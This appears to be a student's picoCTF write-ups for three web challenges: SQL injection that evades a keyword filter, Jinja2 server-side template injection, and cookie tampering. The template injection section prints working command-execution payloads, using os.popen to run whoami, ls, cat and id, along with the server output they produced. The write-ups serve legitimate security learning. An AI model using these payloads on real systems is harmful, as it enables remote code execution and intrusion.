# 1. Web Gauntlet

> Description
Can you beat the filters?
Log in as admin http://shape-facility.picoctf.net:61019/ http://shape-facility.picoctf.net:61019/filter.php

## Solution:

- First i can see the website displays the command which is executed i.e. the SQL query ![Image](image-4.png)
- Now I just injected the following code so that it ignores the latter part of code where password is required. 
![alt text](image-5.png)
- The filters page has updated and the new filters are `or and like = --`
- So instead of `--` we use `;` to end the block
![alt text](image-6.png)
- The filters page has updated and new filters are `or and = like > < --`
- So we are using `;` again
![alt text](image-7.png)
- The filters page has updated and new filters are `or and = like > < -- admin`
- So we can use concatenate to break admin so that our text is undetected 
![alt text](image-8.png)
- Next can also be treated with similar solution
![alt text](image-9.png)
![alt text](image-10.png)
## Flag:

```
picoCTF{y0u_m4d3_1t_79a0ddc6}
```

## Concepts learnt:

- SQL injection is basically just tricking the app into running your own SQL code
- Filters can be bypassed in lots of ways - comments like `--` get blocked, so you use `;` instead
- Different databases have different tricks: PostgreSQL uses `||` to concatenate, SQLite too
- You can break up blacklisted words using concatenation - if they block "admin", you can do `ad'+'min` or similar
- The cool part is that `--` comments out the rest of the query, so you can ignore passwords and other checks
- Pattern matching and string functions are your friends when filters get stricter

## Resources:

- [W3 Schools](https://www.w3schools.com/sql/sql_syntax.asp)
- [Web Exploit CTF](https://ctf101.org/web-exploitation/sql-injection/what-is-sql-injection/)


***

# 2. SSTI1

> I made a cool website where you can announce whatever you want! Try it out!
Additional details will be available after launching your challenge instance.
Hint 
Server Side Template Injection

## Solution:

- tested {{3*3}} and it gave me 9 which shows that this site is capable to Server Side Template Injection
- Then tried some standard exploit commands like: 
- `{{config}}`
> Config {'DEBUG': False, 'TESTING': False, 'PROPAGATE_EXCEPTIONS': None, 'SECRET_KEY': None, 'PERMANENT_SESSION_LIFETIME': datetime.timedelta(days=31), 'USE_X_SENDFILE': False, 'SERVER_NAME': None, 'APPLICATION_ROOT': '/', 'SESSION_COOKIE_NAME': 'session', 'SESSION_COOKIE_DOMAIN': None, 'SESSION_COOKIE_PATH': None, 'SESSION_COOKIE_HTTPONLY': True, 'SESSION_COOKIE_SECURE': False, 'SESSION_COOKIE_SAMESITE': None, 'SESSION_REFRESH_EACH_REQUEST': True, 'MAX_CONTENT_LENGTH': None, 'SEND_FILE_MAX_AGE_DEFAULT': None, 'TRAP_BAD_REQUEST_ERRORS': None, 'TRAP_HTTP_EXCEPTIONS': False, 'EXPLAIN_TEMPLATE_LOADING': False, 'PREFERRED_URL_SCHEME': 'http', 'TEMPLATES_AUTO_RELOAD': None, 'MAX_COOKIE_SIZE': 4093}
- `{{app}}`
> Nothing
- `{{self}}`
> TemplateReference None
- `{{self.__dict__}}`
> '_TemplateReference__context': <Context {'range': <class 'range'>, 'dict': <class 'dict'>, 'lipsum': <function generate_lorem_ipsum at 0x77e7bb551160>, 'cycler': <class 'jinja2.utils.Cycler'>, 'joiner': <class 'jinja2.utils.Joiner'>, 'namespace': <class 'jinja2.utils.Namespace'>, 'url_for': <bound method Flask.url_for of <Flask 'app'>>, 'get_flashed_messages': <function get_flashed_messages at 0x77e7bb5b18b0>, 'config': <Config {'DEBUG': False, 'TESTING': False, 'PROPAGATE_EXCEPTIONS': None, 'SECRET_KEY': None, 'PERMANENT_SESSION_LIFETIME': datetime.timedelta(days=31), 'USE_X_SENDFILE': False, 'SERVER_NAME': None, 'APPLICATION_ROOT': '/', 'SESSION_COOKIE_NAME': 'session', 'SESSION_COOKIE_DOMAIN': None, 'SESSION_COOKIE_PATH': None, 'SESSION_COOKIE_HTTPONLY': True, 'SESSION_COOKIE_SECURE': False, 'SESSION_COOKIE_SAMESITE': None, 'SESSION_REFRESH_EACH_REQUEST': True, 'MAX_CONTENT_LENGTH': None, 'SEND_FILE_MAX_AGE_DEFAULT': None, 'TRAP_BAD_REQUEST_ERRORS': None, 'TRAP_HTTP_EXCEPTIONS': False, 'EXPLAIN_TEMPLATE_LOADING': False, 'PREFERRED_URL_SCHEME': 'http', 'TEMPLATES_AUTO_RELOAD': None, 'MAX_COOKIE_SIZE': 4093}>, 'request': <Request 'http://rescued-float.picoctf.net:61590/announce' [POST]>, 'session': <NullSession {}>, 'g': <flask.g of 'app'>} of None

- Standard command `{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('whoami').read() }}` was used by me 
> root
- So, now since I know this command is using standard os module... i can run some custom commands :>
- `{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('ls').read() }}`
> __pycache__ app.py flag requirements.txt
- `{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('cat flag').read() }}`
> picoCTF{s4rv3r_s1d3_t3mp14t3_1nj3ct10n5_4r3_c001_9451989d}

## Flag:

```
picoCTF{s4rv3r_s1d3_t3mp14t3_1nj3ct10n5_4r3_c001_9451989d}
```

## Concepts learnt:

- To know if a website allows `Server Side Template Injection` we can enter something like `{{3*3}}` and checking inspect or Ctrl+U to know the source code of updated page we can see the chnage as 9 instead of {{3*3}}. 
- This is Jinja2 (Python) template because `{{7*'7'}}` gives `7777777` (string repetition), not `49`
- If it was Twig (PHP) or ERB (Ruby), math operations work differently - both `{{7*7}}` and `{{7*'7'}}` would give `49`
- Once you know it's Jinja2, you can start poking around with `{{config}}`, `{{self}}` etc to see what objects are available
- The trick is accessing the globals through `__init__.__globals__` which lets you get to the `os` module and run commands
- Payload: `{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('whoami').read() }}` basically just lets you execute shell commands
- There are other payloads too like `{{''.__class__.__base__.__subclasses__()[141].__init__.__globals__['sys'].modules['os'].popen("id").read()}}` that do similar stuff

## Resources:

- [Server Side Template Injection with Jinja2](https://onsecurity.io/article/server-side-template-injection-with-jinja2/)
- [PortSwinger](https://portswigger.net/web-security/server-side-template-injection#what-is-server-side-template-injection)
- [PortSwinger](https://www.youtube.com/watch?v=p6ElHfcnlSw)
- [pwnfunction](https://www.youtube.com/watch?v=SN6EVIG4c-0&t=145s)

***

# 3. Cookies

> Who doesn't love cookies? Try to figure out the best one. http://mercury.picoctf.net:21485/

## Solution:

- Initially the cookie name had value -1 
![alt text](image-11.png)
- Then it changed to 0 after entering the nnickerdoodle 
![alt text](image-12.png)
- Every time we change the cookie value the page output chnages as i tried it 1 and website became as follows:
![alt text](image-13.png)
- Then I tried 2 and it said I love oatmeal raisin cookies!
- Then 10 I love biscotti cookies!
- Then I started looking the file which was doing this... and yes got it 
- There I searcehd `picoCTF` and got picoCTF{3v3ry1_l0v3s_c00k135_94190c8a}

## Flag:

```
picoCTF{3v3ry1_l0v3s_c00k135_94190c8a}
```

## Concepts learnt:

- Cookies are just small files that browsers store and send to the server with each request
- The thing is, cookies are stored on YOUR computer, so you can literally just change them whenever you want
- Open dev tools (F12), go to Application tab, and you can edit cookies directly - the server has no idea
- This challenge was basically just changing a cookie value and seeing what happens - totally client-side manipulation
- Applications that trust cookies for important stuff (like determining what you can see) are basically asking to be hacked
- The lesson: never trust the client. If something matters, check it on the server side instead of relying on client-side cookies 

## Resources:

- None
